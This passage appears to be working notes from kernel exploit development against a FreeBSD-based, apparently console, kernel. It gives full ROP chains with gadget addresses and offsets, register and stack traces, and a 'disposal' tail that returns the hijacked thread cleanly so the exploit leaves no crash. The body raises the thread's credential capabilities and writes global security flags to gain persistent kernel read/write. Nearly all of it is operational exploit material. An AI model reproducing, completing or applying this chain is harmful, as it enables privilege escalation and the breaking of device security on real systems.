  [C+0x80] = G_lea_rax(0x80459440)+slide        ; rax = rsp+8 = C+0x90
  [C+0x88] = G_poprcx(0x804993ba)+slide
  [C+0x90] = 0x3E8                              ; delta to S+0x78 (=0x478-0x90)
  [C+0x98] = G_addrax(0x80b67b0d)+slide         ; rax = C+0x90+0x3E8 = C+0x478 = S+0x78
  [C+0xA0] = G_rax2rbp(0x804bbaf6)+slide        ; rbp = S+0x78
  [C+0xA8] = G_poprax(0x80498da9)+slide
  [C+0xB0] = 0x0                               ; eax=0 (normal-wake return)
  [C+0xB8] = G_resume(0x80a86882)+slide         ; mov rsp,rbp;pop rbp;ret -> 0x80e4710c
  (highest C addr used = C+0xC0 = S-0x340, inside the 0x400-byte free scratch)

## 7.7 Register + rsp trace (wake -> clean resume)
  mi_switch ret           rip=[S+0x30] rsp=S+0x38
  lea rax,[rsp+8]          rax=S+0x40    rsp->S+0x40
  pop rcx(-0x470)          rcx=-0x470    rsp->S+0x48
  add rax,rcx              rax=C-0x30    rsp->S+0x50
  mov rsi,rax;pop rbp      rsi=C-0x30 rbp=junk rsp->S+0x60 (rip=[S+0x60])
  lea rsp,[rsi+0x30]       rsp=C  (rip=[C]); [S+0x50/58/60] clobbered(dc), [S+0x68..0x80] intact
  --- C body ---
  G0 mov rax,r15;5 pops    rax=TD   rsp->C+0x38   (r15 now junk = dc)
  pop rcx(0x140);add       rax=TD+0x140
  mov rax,[rax]            rax=ucred
  pop rcx(0x60);add        rax=ucred+0x60
  pop rcx(1<<62);or[rax]   *(ucred+0x60)|=1<<62   <-- cap-62 CONFIRMED path
  lea rax,[rsp+8]          rax=C+0x90
  pop rcx(0x3E8);add       rax=S+0x78
  push rax;pop rbp         rbp=S+0x78
  pop rax(0)               eax=0
  mov rsp,rbp;pop rbp;ret  rsp=S+0x78 -> rbp=[S+0x78]orig -> ret [S+0x80]=0x80e4710c, rsp=S+0x88
  --- kernel _sleep@0x80e4710c (rsp=S+0x88, eax=0) ---
  td_flags fixup; mtx_unlock_spin(*(TD)+0x18) -> spinlock_exit: dec[TD+0x480]1->0; popfq=>IF=1
  epilogue pop rbx/r14/rbp from [S+0x88/90/98] (intact); ret [S+0xA0] -> kern_select
  kern_select: mov r13d,eax(=0); loops; returns to userland. Kernel state consistent.

## 7.8 Preserve-slot statement
  WRITTEN by us:  [S+0x30..0x60] (entry) + [C..C+0xB8] (body, in free scratch).
  [S+0x50]/[S+0x58]/[S+0x60] = rbx/r12/r13 saves: clobbered, PROVEN don't-care (§7.2).
  [S+0x68](r14)/[S+0x70](r15)/[S+0x78](rbp)/[S+0x80](retaddr): NOT written, read intact by resume.
  No baked kstack VA anywhere; every address is P-page-offset or C-relative.

## 7.9 If strict "zero write to [S+0x50..0x80]" is mandated
Impossible with the current gadget set (§7.1). It would require ONE of:
`sub rsp,imm;ret` | `lea rsp,[rsp-imm];ret` | `mov rsp,rax;ret` | `lea rsp,[rax-imm];ret`
| `lea rsp,[rax+rcx];ret` | `pop r10;ret` | clean `mov rsi,rax;ret`/`mov r10,rax;ret`.
Add any one of those to the toolchain and the pivot collapses to <=4 cells landing rsp=C
with ZERO [S+0x50..0x80] writes; the §7.6 body + §7.3 resume are unchanged.

---

# §8 DISPOSAL RESOLVED — full normal return through the catch_signals epilogue (DisposalAnalysis, 2026-12-14)

## §8.1 Root cause of BOTH hangs (verified vs 14.22/kernel.elf)

The re-park (`_sleep` forever) and the earlier skip-the-epilogue "clean-resume" fail for
TWO DIFFERENT reasons; the "td_oncpu landmine" and "stale select state" attributions are
secondary/incidental, not the primary killers.

**(1) RE-PARK hangs because the woken thread still OWNS a spin mutex.**
On the select no-signal fast path, `sleepq_catch_signals` (0x80e47180) reaches
`0x80e472bc: call sleepq_switch(0x80e46fd0); jmp 0x80e473bd` — it goes STRAIGHT to its
epilogue after the switch; it does NO unlock itself. `sleepq_switch` tail-jmps to
`mi_switch` (0x80e4705c `jmp 0x80e32a30`), so `mi_switch` returns directly to 0x80e472c7.
On the woken side the thread holds `td_lock` as a SPIN mutex (sched runq lock) with
`critnest`>0 from the matching `spinlock_enter`. That lock is released ONLY by the wrapper
`sleepq_wait_sig` (0x80e47100) at `0x80e4715e: call 0x806d03f0`, which is
`thread_unlock`/`__mtx_unlock_spin(td_lock)` (sets cookie=MTX_UNOWNED 0x04, then
`jmp 0x80c1cf80` = spinlock_exit). VERIFIED: 0x806d03f0 reads `td_critnest`(td+0x114),
`lea rsi,[rdi-0x18]`(=td_lock), decrements mtx_recurse or stores 0x04, tail-jmps
spinlock_exit. The MINBODY re-park NEVER reaches that unlock → `td_lock` stays owned +
preemption stays disabled → `_sleep`→`mi_switch` "switch while holding spinlock" /
self-deadlock on the next thread_lock → delayed watchdog panic. This is the primary,
deterministic cause of the clean-hit re-park hang.

**(2) The earlier "clean-resume" crashed because it SKIPPED the catch_signals epilogue.**
The broken variants force-resumed to [S+0x80] or jumped straight to the wrapper RA
0x80e4710c (SFREAD-style, see dce_cap62 SFREAD body), which does NOT restore
r12/r13/r14/r15 — leaving them as BODY garbage. The wrapper preserves only rbx/r14/rbp
(push r14;push rbx; it does NOT save r12/r13/r15); it relies on catch_signals' epilogue to
restore them. On return the select caller `seltdwait` (0x8094c500, VERIFIED r13=curthread
via `mov r13,gs:[0]`@0x8094c511, r12=arg1 wchan) dereferences r13 (`mov rax,[r13+0x08]`@
0x8094c6ae) and r12 on its post-sleep signal path → garbage deref → HARD-LOCK. Fix: resume
THROUGH the epilogue so r12-r15/rbp are restored from the pristine save slots.

**td_oncpu is NOT a landmine here.** The thread is woken by the SAME selwakeup as the other
127 threads; by the time the ROP runs it is RUNNING on a cpu, so td_oncpu (td+0x524) already
holds a valid cpu index. Writing it was correctly reverted — it was never the problem. The
disposal returns the running thread to userland, so td_oncpu stays valid untouched.

## §8.2 What a NORMAL wake does that re-park skips (deliverable #1)

From the hijack slot [S+0x30] a natural wake runs, in order:
1. `sleepq_catch_signals` epilogue 0x80e473bd — restores rbx/r12/r13/r14/r15/rbp, ret→wrapper.
2. `sleepq_wait_sig` wrapper 0x80e47100 — `thread_unlock(td)` @0x80e4715e (**releases td_lock
   spin mutex + spinlock_exit** — the step whose omission hangs the re-park), clears td_flags
   bits, returns rcatch to seltdwait.
3. `seltdwait` tail (0x8094c6a2+) — post-sleep signal recheck (`0x80d2f990`: returns
   `(*0x81b1be0c==4)`; static .data=1, so normally 0 → r13/r12 deref path skipped anyway),
   then the selfd relock loop and seltd handling.
4. `kern_select` cleanup — `seltdclear(td)`: frees the thread's selfd SLIST, unlinks each
   selinfo si_tdlist TAILQ entry, resets td->td_sel; then fd_set copyout to userland.
5. sys_select → syscall return → userland; the thread loops and re-parks cleanly on its own.

The `_sleep` re-park performs NONE of 1–5. My disposal performs ALL of 1–5 via real kernel
code, so there is no stale selfd/selinfo/seltd and no held lock — both failure modes are
eliminated at once.

## §8.3 RANKED disposal

**#1 (CHOSEN) — Full normal return through the real epilogue.** Fewest preconditions: only
needs [S+0x60..0x80] pristine (we preserve them) and [S+0x30] restored to its natural value.
The kernel itself does thread_unlock, select teardown, cred refresh and syscall return. No
td_oncpu touch, no lock gadgetry, no stale state. Bit-identical to a real wake.

**#2 — Re-park AFTER an explicit thread_unlock in the ROP.** Call 0x806d03f0 with
rdi=*(TD)+0x18 then `_sleep`. Requires a `mov rdi,rax`-class gadget (not in the current set)
to load the computed lock arg, plus a call frame. More preconditions than #1; it also leaves
stale selfd/selinfo (a later selwakeup/pipe-close can still fault). Fallback only.

**#3 — current re-park (no unlock).** BROKEN (owns td_lock → deadlock). Abandon.

## §8.4 CONCRETE ROP — disposal tail (standalone resume-only body; splice ucred/SF writes before it)

Cells at C+off (C=S-0x400). G_LEARAX at cell offset L yields rax=C+L+0x10.
General deltas: GST write of V to abs addr A → rax=A-0x60, so `add` delta=(A-S)+0x390-L.
Set-reg-to abs addr A (via G_RAX2RBP) → delta=(A-S)+0x400-0x10-L.

  C+0x00 g(G_LEARAX)             ; rax=C+0x10
  C+0x08 g(GPC)                  ; rcx=0x3d0
  C+0x10 0x3d0
  C+0x18 g(GADD)                 ; rax=C+0x3e0=S-0x20
  C+0x20 g(GPC)                  ; rcx=0xC0DE
  C+0x28 0xC0DE
  C+0x30 g(GST)                  ; *(S+0x40)=0xC0DE  SENTINEL (in add-rsp-0x18 skip gap; harmless, readable)
  C+0x38 g(G_LEARAX)             ; rax=C+0x48
  C+0x40 g(GPC)                  ; rcx=0x388
  C+0x48 0x388
  C+0x50 g(GADD)                 ; rax=C+0x3d0=S-0x30
  C+0x58 g(GPC)                  ; rcx=g(0x80e472c7)  natural catch_signals return
  C+0x60 g(0xffffffff80e472c7)
  C+0x68 g(GST)                  ; *[S+0x30]=g(0x80e472c7)  restore natural hijack slot
  C+0x70 g(G_LEARAX)             ; rax=C+0x80
  C+0x78 g(GPC)                  ; rcx=0x3a8
  C+0x80 0x3a8
  C+0x88 g(GADD)                 ; rax=C+0x428=S+0x28
  C+0x90 g(G_RAX2RBP)            ; rbp=S+0x28  (push rax clobbers consumed cell C+0x90, ok)
  C+0x98 g(G_RESUME)             ; rsp=S+0x28; pop rbp<-[S+0x28](dead mi_switch slot); rsp=S+0x30;
                                 ;   ret<-[S+0x30]=g(0x80e472c7); rsp=S+0x38

Then 0x80e472c7 `jmp 0x80e473bd` (epilogue), rsp=S+0x38:
  add rsp,0x18 -> S+0x50
  pop rbx <-[S+0x50]  (ENTRY junk C-8; wrapper overwrites via `mov ebx,eax` — DON'T CARE)
  pop r12 <-[S+0x58]  (ENTRY G_RESUME ptr junk; seltdwait r12-deref needs P_PPWAIT(0x40) which a
                       long-lived select thread never has, AND *0x81b1be0c!=4 -> path dead — SAFE.
                       Optional belt+braces: GST-write [S+0x58]=TD before resume, delta=(0x58)+0x390-L.)
  pop r13 <-[S+0x60]  = TD (PRISTINE) ✓     pop r14 <-[S+0x68] (PRISTINE) ✓
  pop r15 <-[S+0x70]  (PRISTINE) ✓          pop rbp <-[S+0x78] (PRISTINE) ✓
  ret     <-[S+0x80]  = 0x80e4710c wrapper -> thread_unlock(td) -> seltdwait -> kern_select
                        (seltdclear + copyout) -> sys_select -> userland. CLEAN.

Notes for the probe:
- Keep the current ENTRY unchanged (it already pivots to C and preserves [S+0x60..0x80]).
- Splice the §7.6 ucred/securityFlags BODY BEFORE C+0x00 of this tail; recompute each
  G_LEARAX delta with its new L via the general rule. The ROOT body's leading
  `G0 + five 0n cells` already leaves r12=0, so the epilogue's `mov eax,r12d` returns 0 =>
  select returns 0 (no spurious EINTR) — purely cosmetic.
- STRATEGY: per-thread td_ucred(td+0x140) elevation is transient (td_ucred refreshes from
  p_ucred at the next syscall entry once the thread returns to userland). For a PERSISTENT
  primitive, keep the securityFlags/qaFlags GLOBAL writes (0x81c94028/30/64 — SF.data, apply
  the +0x3710 14.00 .data delta caveat) in the BODY; those enable mdbg kernel R/W and survive
  regardless of the thread's fate. Then dispose via this §8.4 full-return tail.
- SENTINEL READ: the thread returns ASYNC (it re-schedules up through the syscall path), so
  the 0xC0DE at [S+0x40] may not be captured by a 20ms post-fire read — survival (console
  stays up) IS the pass signal. Dwell >=300ms before reading if you want the sentinel.
